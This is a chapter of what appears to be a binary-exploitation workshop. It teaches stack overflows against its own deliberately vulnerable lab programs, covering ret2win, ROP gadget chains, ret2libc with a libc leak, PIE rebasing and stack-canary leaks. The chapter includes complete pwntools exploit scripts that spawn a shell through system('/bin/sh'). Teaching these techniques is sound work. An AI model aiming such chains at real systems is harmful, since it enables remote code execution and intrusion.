# 2. Stack corruption and ROP

The stack keeps return addresses right next to buffers you can write into. That one design choice is the reason this chapter exists. It starts with jumping to a function that's already there, moves on to building your own call chains out of gadgets, and ends with leaking libc and calling `system`.

> **Hands-on:** these are guided exercises in the workshop. Run `python3 tutorial.py guide ret2win`, then `guide ret2libc`.

## 2.1 ret2win: control saved RIP

The bug in `labs/src/ret2win.c` is about as simple as it gets:

```c
void vuln(void) {
    char buf[32];
    read(0, buf, 0x100);
}
```

The binary also contains `win()`, but no normal execution path calls it. The compiler created this frame with a saved return address **40 bytes** after `buf`:

```text
32 bytes of buf | 8-byte saved RBP | 8-byte saved RIP
                                      ^
                                      replace with win
```

Build and inspect it:

```bash
cd labs && make bin/ret2win && cd ..
pwn checksec labs/bin/ret2win
objdump -d -M intel labs/bin/ret2win | sed -n '/<vuln>:/,/^$/p'
```

### Read the relevant disassembly

You do not need to understand every instruction. Find the prologue, the buffer's offset, and the return sequence:

```asm
vuln:
    push rbp                 # Save the caller's frame pointer.
    mov  rbp, rsp            # Establish this frame.
    sub  rsp, 0x20           # Reserve 32 bytes for buf.
    ...
    lea  rax, [rbp-0x20]     # buf begins at rbp-0x20.
    ...                      # Set arguments and call read.
    leave                    # mov rsp, rbp ; pop rbp
    ret                      # Pop the saved return address into RIP.
```

Because `buf` starts at `rbp-0x20`, it takes `0x20` bytes to reach saved RBP and another 8 to reach saved RIP: `0x20 + 8 = 40`. `leave` restores the caller's stack frame, and `ret` consumes the overwritten word. This small prologue-to-`ret` analysis is often enough to derive the offset without a crash pattern.

The important build flags are `-no-pie -fno-stack-protector`: `win` has a fixed address and no canary blocks the overwrite. NX is still enabled, which is why reusing existing code is easier than injecting shellcode.

The exploit is three words of logic:

```python
from pwn import *

context.binary = elf = ELF('./labs/bin/ret2win', checksec=False)
io = process(elf.path)
ret = ROP(elf).find_gadget(['ret']).address

payload = flat(
    b'A' * 40,       # Reach saved RIP.
    ret,             # Align the stack; see below.
    elf.sym.win,     # vuln's ret jumps here.
)
io.sendafter(b'Send your name:\n', payload)
print(io.recvall().decode())
```

Run the complete asserted version:

```bash
python3 labs/exploits/ret2win.py
```

### Why the extra `ret`?

Each `ret` pops 8 bytes. Without the extra gadget, `win` may enter with `RSP % 16 == 0` instead of the SysV-required 8. Many functions tolerate this; a libc function using aligned SSE instructions such as `movaps` may crash. Adding a plain `ret` shifts the stack by 8 bytes. If a ROP chain crashes at a seemingly valid libc function, test alignment before changing addresses.

### If there is no `win`

The primitive is still “execute a chosen existing address.” Useful targets include:

- a function that prints the flag;
- `puts(secret)` after setting `RDI`;
- `system('/bin/sh')` after locating libc;
- a syscall gadget with a prepared register state.

## 2.2 ROP: turn one return into many calls

A gadget is a short existing instruction sequence ending in `ret`, for example:

```asm
pop rdi ; ret
```

When `ret` reaches this gadget, the next stack word is popped into `RDI`; its `ret` then pops another word into `RIP`. This chain:

```python
flat(pop_rdi, elf.got.puts, elf.plt.puts)
```

is equivalent to:

```c
puts(elf.got.puts);
```

The chain's stack layout is:

| Word | Consumed by | Meaning |
|---|---|---|
| `pop_rdi` | Vulnerable function's `ret` | Start gadget |
| `elf.got.puts` | `pop rdi` | First argument |
| `elf.plt.puts` | Gadget's `ret` | Call imported `puts` |
| next address | `puts`'s return | Continue the chain |

Find gadgets with pwntools:

```python
rop = ROP(elf)
pop_rdi = rop.find_gadget(['pop rdi', 'ret']).address
ret = rop.find_gadget(['ret']).address
```

Or inspect externally:

```bash
ROPgadget --binary labs/bin/ret2libc --only 'pop|ret'
```

Gadgets in the main executable are stable under ASLR only for non-PIE builds. For PIE, find their offsets and add the leaked PIE base. Libc gadgets likewise use libc-relative offsets. Modern GCC may omit the usual CSU gadgets, so this lab links `src/gadgets.S` to supply an explicit `pop rdi; ret`; real challenges require using whatever gadgets are actually present.

## 2.3 ret2libc: leak, rebase, call system

`labs/src/ret2libc.c` has no `win` and does not import `system`. It does import `puts`, which gives us both a print function and a resolved libc pointer.

The exploit has two stages:

```mermaid
sequenceDiagram
    participant E as Exploit
    participant B as Binary
    participant L as Libc
    E->>B: Overflow: puts(puts@got), then vuln()
    B->>L: Resolve/read puts address
    L-->>E: Leaked puts pointer
    E->>E: libc_base = leak - puts offset
    E->>B: Second overflow: system('/bin/sh')
    B->>L: Execute rebased libc chain
```

### Stage 1: leak a resolved function

The lab's overflow offset is 72: a 64-byte buffer plus saved `RBP`.

```python
rop = ROP(elf)
pop_rdi = rop.find_gadget(['pop rdi', 'ret']).address
ret = rop.find_gadget(['ret']).address

stage1 = flat(
    b'A' * 72,
    pop_rdi,
    elf.got.puts,
    ret,
    elf.plt.puts,
    ret,           # Re-enter vuln with its normal stack alignment.
    elf.sym.vuln,  # Get a second input instead of exiting.
)
io.sendafter(b'Stage input:\n', stage1)
puts_address = u64(io.recvline(keepends=False)[:8].ljust(8, b'\0'))
```

`puts` treats the GOT entry as a C string, so it prints the pointer's nonzero little-endian bytes until a NUL. This is a convenient leak, not a general exact 8-byte read. `printf('%s', got)` has the same limitation; a real `write(1, got, 8)` leak is cleaner when available.

### Stage 2: derive libc addresses

The offsets must come from the exact target libc:

```python
libc.address = puts_address - libc.sym.puts
bin_sh = next(libc.search(b'/bin/sh\0'))
libc_rop = ROP(libc)
libc_pop_rdi = libc_rop.find_gadget(['pop rdi', 'ret']).address
libc_ret = libc_rop.find_gadget(['ret']).address

stage2 = flat(
    b'A' * 72,
    libc_pop_rdi,
    bin_sh,
    libc_ret,
    libc.sym.system,
    libc_ret,
    libc.sym.exit,  # Do not return into uncontrolled stack data.
)
io.sendafter(b'Stage input:\n', stage2)
io.interactive()
```

The complete solver locates the local libc with `ldd`, asserts the shell result, and supports `LIBC=` for a supplied remote libc:

```bash
python3 labs/exploits/ret2libc.py
python3 labs/exploits/ret2libc.py LIBC=/path/to/libc.so.6
```

**Libc identity is critical.** A distro's system libc is not automatically the remote libc. Match a supplied file, build ID, or several leaked symbol offsets. A wrong file can produce a plausible base but crash at a bad gadget or `system` offset.

### ret2plt versus ret2libc

Calling `puts@plt` needs only the binary's import; it does not require libc's base. Calling libc's `system` does. A common exploit therefore starts with binary-only PLT/GOT ROP, leaks libc, and returns to a vulnerable function for the second stage.

## 2.4 PIE: same offsets, randomized base

For a PIE binary, `elf.sym.vuln` initially describes a relative virtual address. If a leak identifies `main` at runtime:

```python
main_offset = elf.sym.main
elf.address = main_leak - main_offset
win = elf.sym.win
```

Use a leak tied to a known symbol or instruction. An arbitrary code pointer is not enough until you identify what it points to. Leaking a return address into `main+N`, a function pointer, or a GOT/PLT-related code pointer is common.

After rebasing, the exploit logic is identical. Do not hardcode `0x5555...` from GDB; compute the base on every run.

## 2.5 Stack canaries: preserve, do not “disable”

A canary is a random value placed between local buffers and control data. The function compares it before returning:

```asm
mov rax, [rbp-8]      ; typical location, compiler dependent
xor rax, fs:0x28
jne __stack_chk_fail
```

The `canary` lab first exposes a format-string leak, then permits an overflow. Its solver sends a positional `%p`, recovers the canary, and writes it back unchanged:

```python
canary = int(io.recvline(), 16)
payload = flat(
    b'A' * 40,
    canary,       # Exact original value at its original slot.
    b'B' * 8,     # Saved RBP.
    ret,
    elf.sym.win,
)
```

Run:

```bash
python3 labs/exploits/canary.py
# If the compiler changes the leak position:
python3 labs/exploits/canary.py CANARY_POS=13
```

The canary's low byte is zero on little-endian Linux. This can terminate string-based overflows, which is why a separate leak plus a binary-safe `read` is a clean teaching case.

In a fork-per-connection service, children may inherit the same canary. Bytewise brute force can then recover it by observing whether a child crashes. This is noisy and only works under that process model; never assume it for `exec`-per-connection services.

## 2.6 Other stack techniques worth recognizing

These are variations of the same primitives, not separate magic:

- **ret2csu:** older non-stripped GCC binaries may contain `__libc_csu_init` gadgets that populate several registers, useful when simple pop gadgets are missing. Modern builds may omit them.
- **Stack pivot:** a gadget such as `leave; ret` or `pop rsp; ret` moves `RSP` to attacker-controlled data. Useful when the original overflow is short but a larger fake stack can be staged in `.bss` or the heap.
- **Shellcode:** if a memory region is writable and executable and its address is known, jump to injected bytes. NX normally prevents the simple stack version.
- **mprotect ROP:** call `mprotect(page, size, PROT_READ|PROT_WRITE|PROT_EXEC)`, then jump to staged shellcode. Requires argument control and an allowed syscall.
- **Partial overwrite:** overwrite only low bytes of a saved code pointer when mappings share high bytes. Feasibility depends on relative addresses and entropy; a full leak is usually more reliable.
- **32-bit ret2libc:** arguments are on the stack rather than in `RDI`. A typical chain is `func`, return address, arg1, arg2; do not reuse amd64 gadget chains.

## 2.7 Debug the chain, not the payload length

In pwndbg:

```gdb
break vuln
run
# Step to the vulnerable function's ret, then inspect the future chain.
x/20gx $rsp
ni
# At pop rdi: verify the next word is the intended argument.
x/i $rip
info registers rdi rsp
```

| Symptom | Likely cause |
|---|---|
| Crash at `ret`, noncanonical stack value | Wrong saved-RIP offset or packing endianness |
| Correct first gadget, wrong argument | Chain word order is wrong |
| Crash inside libc at `movaps` | Add/remove one plain `ret` to fix alignment |
| `puts` leak gives an empty/short line | Pointer bytes contain an early NUL; parse actual received bytes |
| Stage 1 works, stage 2 crashes | Wrong libc, stale base arithmetic, or different second-stage alignment |
| `stack smashing detected` | Canary value or canary offset is wrong |
| Local works, remote fails | Runtime/libc/protocol mismatch, not necessarily a bad offset |
